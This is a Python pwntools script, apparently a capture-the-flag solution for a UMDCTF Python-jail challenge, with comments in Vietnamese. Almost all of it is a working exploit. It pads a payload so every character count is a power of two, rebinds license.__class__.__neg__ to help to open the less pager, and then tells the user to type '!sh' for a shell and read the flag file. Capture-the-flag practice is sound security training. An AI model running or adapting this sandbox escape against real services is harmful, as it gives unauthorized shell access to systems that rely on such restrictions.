from pwn import *
from collections import Counter
import sys

# Đổi thành remote('challs.umdctf.io', 30306) để lấy Flag thật
p = remote('127.0.0.1', 1449)
# p = remote('challs.umdctf.io', 30306)

# Payload Thần Thánh: Kích hoạt help(license) thông qua toán tử âm (-)
# Mẹo: Khai báo l=1 để có biến l, và .1; 1.; để vừa đủ 4 dấu chấm.
base_payload = "l=1;license.__class__.__neg__=help;-license;1.;.1;"

counts = Counter(base_payload)

# Trọng số mục tiêu ép buộc (bắt buộc phải khớp hoàn hảo)
targets = {
    '-': 1,
    'a': 2,
    '.': 4,
    'g': 8,
    'h': 16,
    'p': 32,
    '1': 64,
    'i': 128,
    'n': 256,
    'c': 512,
    's': 1024,
    'e': 2048,
    '_': 4096,
    '=': 8192,
    ';': 16384,
    'l': 32768
}

# 1. Đệm các chữ cái và số 1 (Mỗi lệnh tốn 1 '=', 1 ';', 1 'l')
pad_others = ""
letters = ['a', 'g', 'h', 'p', 'i', 'n', 'c', 's', 'e', '_']
for c in letters:
    need = targets[c] - counts[c]
    if need > 0:
        pad_others += c * need + "=l;"

need_1 = targets['1'] - counts['1']
if need_1 > 0:
    # Biến không thể bắt đầu bằng số, nên ta nhét chữ 'l' lên trước
    pad_others += "l" + "1" * need_1 + "=l;"

# 2. Giải hệ phương trình để tìm số lượng đệm cho l, =, ;
B_eq = counts['=']
B_semi = counts[';']
B_l = counts['l']

# Đệm '=' bằng "l=l;" | Đệm ';' bằng "l;" | Đệm 'l' bằng "l*x=l;"
y = targets['='] - B_eq - 12
z = targets[';'] - B_semi - 12 - y
x = targets['l'] - B_l - 13 - 2*y - z

if y < 0 or z < 0 or x < 0:
    log.error("Toán học bế tắc! Liên hệ tác giả script.")
    sys.exit(1)

# 3. Ráp nối các khối lệnh đệm siêu an toàn
pad_l = "l" * x + "=l;"
pad_eq = "l=l;" * y
pad_semi = "l;" * z

# Ráp payload (base_payload để cuối cùng để kích hoạt Pager ngay khi chạy xong)
final_payload = pad_others + pad_l + pad_eq + pad_semi + base_payload

# KIỂM TRA TOÁN HỌC NGHIÊM NGẶT
final_counts = Counter(final_payload)
vals = sorted(final_counts.values())
expected = [2**i for i in range(16)]
if vals != expected:
    log.error(f"Gãy toán học! \nThực tế: {vals}\nKỳ vọng: {expected}")
    sys.exit(1)

log.success("Payload PERFECT (65535 chars, AST-Safe) đã sẵn sàng!")
p.recvuntil(b"> ")
p.sendline(final_payload.encode())

log.success("=====================================================")
log.success("   ĐANG CHỜ PAGER (LESS) MỞ RA... ĐỪNG BẤM ENTER!    ")
log.success("-----------------------------------------------------")
log.success(" 1. Khi script treo, hãy gõ chính xác: !sh          ")
log.success(" 2. Nhấn phím Enter (để thực thi lệnh sh từ Pager)   ")
log.success(" 3. Bạn đã có shell! Gõ: cat /srv/app/flag* ")
log.success("=====================================================")

p.interactive()